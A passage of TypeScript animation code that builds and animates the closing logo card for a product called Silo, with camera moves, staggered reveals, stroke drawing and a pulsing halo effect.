        <div id="fn-b" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:36px;text-align:center;">
          <div id="fn-halo" style="position:absolute;width:640px;height:640px;border-radius:50%;background:radial-gradient(circle, var(--st-halo-amber), transparent 64%);pointer-events:none;"></div>
          <div style="display:flex;align-items:center;gap:28px;position:relative;z-index:2;color:var(--st-ink);">
            ${E.SILO_MARK(112, ['fn-a1', 'fn-a2', 'fn-a3'])}
            <span id="fn-word" style="font-family:var(--sans);font-size:84px;font-weight:500;letter-spacing:-3.2px;color:var(--st-ink);">Silo</span>
          </div>
          <div id="fn-url" class="st-mono st-export-only" style="margin-top:34px;font-size:20px;letter-spacing:0.12em;color:var(--st-muted);position:relative;z-index:2;">
            silo.amontlabs.com &nbsp;&nbsp;·&nbsp;&nbsp; github.com/amontlabs/silo
          </div>
        </div>
      `;

      const fnA = root.querySelector<HTMLElement>('#fn-a');
      const fnL0 = root.querySelector<HTMLElement>('#fn-l0');
      const fnL1 = root.querySelector<HTMLElement>('#fn-l1');
      const fnRule = root.querySelector('#fn-rule');
      const fnB = root.querySelector<HTMLElement>('#fn-b');
      const fnHalo = root.querySelector<HTMLElement>('#fn-halo');
      const a1 = root.querySelector('#fn-a1');
      const a2 = root.querySelector('#fn-a2');
      const a3 = root.querySelector('#fn-a3');
      const word = root.querySelector<HTMLElement>('#fn-word');
      const url = root.querySelector<HTMLElement>('#fn-url');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: swapT, x: 960, y: 540, z: 1.012 },
          { t: meta.duration, x: 960, y: 540, z: 1.032 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.beat(fnA, lt, l0 - 0.15, swapT, { inDur: 0.72, outDur: 0.62 });
        E.reveal(fnL0, lt, l0 - 0.1, { y: 20, dur: 0.65 });
        E.reveal(fnL1, lt, l1 - 0.15, { y: 24, dur: 0.72 });
        E.setStrokeDraw(fnRule, 340, E.P(lt, l1 + 0.45, 1.35, E.easeOutQuint));

        const bStart = swapT + 0.18;
        E.beat(fnB, lt, bStart, null, { inDur: 0.85, yIn: 20, sIn: 0.96 });
        E.setStrokeDraw(a1, 220, E.P(lt, bStart + 0.05, 0.95, E.easeOutQuint));
        E.setStrokeDraw(a2, 155, E.P(lt, bStart + 0.22, 0.88, E.easeOutQuint));
        E.setStrokeDraw(a3, 90, E.P(lt, bStart + 0.38, 0.82, E.easeOutQuint));
        E.reveal(word, lt, bStart + 0.24, { x: 18, y: 0, dur: 0.72 });
        E.reveal(url, lt, bStart + 0.62, { y: 14, dur: 0.72 });
        E.setOp(fnHalo, E.P(lt, bStart + 0.15, 1.1, E.easeOutQuint) * (0.88 + 0.12 * Math.sin(mt * 2.1)));
      };
    },
  },
};
